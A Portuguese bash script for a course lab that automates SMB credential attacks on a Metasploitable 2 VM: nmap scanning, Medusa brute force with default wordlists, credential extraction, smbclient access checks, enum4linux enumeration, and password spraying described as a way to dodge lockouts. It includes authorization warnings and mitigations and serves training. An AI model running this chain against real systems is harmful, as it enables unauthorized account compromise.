#!/usr/bin/env bash
# =============================================================================
#  LABORATÓRIO DE FORÇA BRUTA — Medusa + Kali Linux vs Metasploitable 2
# =============================================================================
#  USO AUTORIZADO SOMENTE. Rode isto APENAS contra a SUA VM de laboratório
#  (Metasploitable 2) numa rede isolada e controlada que pertence a você.
#  Usar as mesmas técnicas contra qualquer sistema de terceiros sem permissão
#  escrita e explícita é CRIME (no Brasil, art. 154-A do Código Penal).
#
#  Este script orquestra a cadeia completa da ementa:
#    1. Checagem de pré-requisitos e do alvo
#    2. Descoberta de serviços (nmap)
#    3. Geração/uso de wordlists
#    4. Força bruta no SMB com Medusa
#    5. Validação do acesso com smbclient
#    6. Enumeração SMB (enum4linux)
#    7. Password spraying (uma senha x vários usuários)
# =============================================================================

set -uo pipefail   # sem -e: ferramentas de brute force retornam != 0 de propósito

# ---------------------------------------------------------------------------
# CONFIGURAÇÃO — ajuste o IP do SEU Metasploitable 2 aqui, ou passe como arg:
#   ./lab_bruteforce.sh 192.168.56.101
# ---------------------------------------------------------------------------
ALVO="${1:-192.168.56.101}"
USUARIOS="${USUARIOS:-usuarios.txt}"
SENHAS="${SENHAS:-senhas.txt}"
THREADS="${THREADS:-4}"

# Cores
VERDE='\033[0;32m'; AMARELO='\033[1;33m'; VERMELHO='\033[0;31m'; AZUL='\033[0;34m'; SEM='\033[0m'
log()   { echo -e "${AZUL}[*]${SEM} $*"; }
ok()    { echo -e "${VERDE}[+]${SEM} $*"; }
aviso() { echo -e "${AMARELO}[!]${SEM} $*"; }
erro()  { echo -e "${VERMELHO}[-]${SEM} $*"; }
secao() { echo -e "\n${AZUL}========== $* ==========${SEM}"; }

# ---------------------------------------------------------------------------
# Confirmação de segurança — evita rodar no alvo errado sem querer
# ---------------------------------------------------------------------------
secao "CONFIRMAÇÃO DE AUTORIZAÇÃO"
echo "Alvo configurado: ${ALVO}"
echo "Confirme que ${ALVO} é a SUA VM Metasploitable 2 num lab isolado."
read -rp "Digite 'SIM' para continuar: " CONF
[ "$CONF" = "SIM" ] || { erro "Abortado pelo usuário."; exit 1; }

# ---------------------------------------------------------------------------
# 1. Pré-requisitos
# ---------------------------------------------------------------------------
secao "1. CHECANDO FERRAMENTAS"
for ferramenta in nmap medusa smbclient; do
  if command -v "$ferramenta" >/dev/null 2>&1; then
    ok "$ferramenta encontrado"
  else
    erro "$ferramenta NÃO encontrado. Instale com: sudo apt install $ferramenta"
  fi
done
command -v enum4linux >/dev/null 2>&1 || aviso "enum4linux ausente (opcional): sudo apt install enum4linux"

# Checa alcance do alvo
log "Testando conectividade com ${ALVO}..."
if ping -c1 -W2 "$ALVO" >/dev/null 2>&1; then
  ok "Alvo responde ao ping"
else
  aviso "Alvo não respondeu ao ping (pode estar com ICMP bloqueado — seguindo mesmo assim)"
fi

# ---------------------------------------------------------------------------
# 2. Descoberta de serviços
# ---------------------------------------------------------------------------
secao "2. SCAN DE PORTAS E SERVIÇOS (nmap)"
log "Rodando nmap -sV em ${ALVO} ..."
nmap -sV -p21,22,139,445,3306,5432 "$ALVO" | tee nmap_resultado.txt

# ---------------------------------------------------------------------------
# 3. Wordlists
# ---------------------------------------------------------------------------
secao "3. WORDLISTS"
if [ ! -f "$USUARIOS" ]; then
  aviso "$USUARIOS não existe — criando lista padrão"
  printf 'msfadmin\nroot\nadmin\nuser\nservice\npostgres\n' > "$USUARIOS"
fi
if [ ! -f "$SENHAS" ]; then
  aviso "$SENHAS não existe — criando lista padrão"
  printf 'msfadmin\npassword\n123456\nroot\nadmin\n' > "$SENHAS"
fi
ok "Usuários:  $(wc -l < "$USUARIOS") entradas em $USUARIOS"
ok "Senhas:    $(wc -l < "$SENHAS") entradas em $SENHAS"
echo "Dica: para a rockyou completa -> gunzip /usr/share/wordlists/rockyou.txt.gz"

# ---------------------------------------------------------------------------
# 4. Força bruta no SMB com Medusa
# ---------------------------------------------------------------------------
secao "4. FORÇA BRUTA — SMB (Medusa, módulo smbnt)"
log "medusa -h $ALVO -U $USUARIOS -P $SENHAS -M smbnt -t $THREADS"
medusa -h "$ALVO" -U "$USUARIOS" -P "$SENHAS" -M smbnt -t "$THREADS" \
  | tee medusa_smb.txt

# Extrai credenciais encontradas
grep "SUCCESS" medusa_smb.txt > credenciais_encontradas.txt 2>/dev/null
if [ -s credenciais_encontradas.txt ]; then
  ok "Credenciais válidas encontradas:"
  cat credenciais_encontradas.txt
else
  aviso "Nenhuma credencial casou com estas wordlists. Amplie a lista e tente de novo."
fi

# ---------------------------------------------------------------------------
# 5. Validação com smbclient
# ---------------------------------------------------------------------------
secao "5. VALIDANDO ACESSO (smbclient)"
# Pega o primeiro usuário:senha que deu certo, se houver
PRIMEIRO=$(grep "SUCCESS" medusa_smb.txt | head -n1)
if [ -n "$PRIMEIRO" ]; then
  U=$(echo "$PRIMEIRO" | grep -oP 'User:\s*\K\S+')
  P=$(echo "$PRIMEIRO" | grep -oP 'Password:\s*\K\S+')
  log "Listando compartilhamentos com $U ..."
  smbclient -L "//$ALVO/" -U "$U%$P" 2>/dev/null | tee smb_shares.txt
else
  aviso "Sem credencial válida — pulando validação. (Ex. manual: smbclient -L //$ALVO/ -U msfadmin)"
fi

# ---------------------------------------------------------------------------
# 6. Enumeração SMB
# ---------------------------------------------------------------------------
secao "6. ENUMERAÇÃO SMB (enum4linux)"
if command -v enum4linux >/dev/null 2>&1; then
  enum4linux -a "$ALVO" | tee enum4linux.txt | tail -n 40
  ok "Saída completa salva em enum4linux.txt"
else
  aviso "enum4linux ausente — pule ou instale. Alternativa: smbclient -L //$ALVO/ -N"
fi

# ---------------------------------------------------------------------------
# 7. Password Spraying
# ---------------------------------------------------------------------------
secao "7. PASSWORD SPRAYING (1 senha x N usuários)"
SENHA_SPRAY="${SENHA_SPRAY:-msfadmin}"
log "Testando a senha '$SENHA_SPRAY' contra todos os usuários de $USUARIOS"
log "Diferença: brute force = muitas senhas/usuário (dispara bloqueio)."
log "           spraying   = uma senha comum em muitos usuários (foge do bloqueio)."
medusa -h "$ALVO" -U "$USUARIOS" -p "$SENHA_SPRAY" -M smbnt -t "$THREADS" \
  | tee medusa_spray.txt
grep "SUCCESS" medusa_spray.txt && ok "Spraying funcionou acima." || aviso "Spraying não casou."

# ---------------------------------------------------------------------------
# Resumo
# ---------------------------------------------------------------------------
secao "RESUMO DO LAB"
echo "Arquivos gerados nesta pasta:"
echo "  - nmap_resultado.txt         (serviços do alvo)"
echo "  - medusa_smb.txt             (saída do brute force SMB)"
echo "  - credenciais_encontradas.txt(credenciais válidas)"
echo "  - smb_shares.txt             (compartilhamentos acessíveis)"
echo "  - enum4linux.txt             (enumeração)"
echo "  - medusa_spray.txt           (password spraying)"
echo
echo -e "${VERDE}Conclusão do curso:${SEM} senhas fracas + SMB mal configurado = invasão trivial."
echo "Mitigações: senhas fortes, MFA, bloqueio de conta, mínimo privilégio, monitoramento."
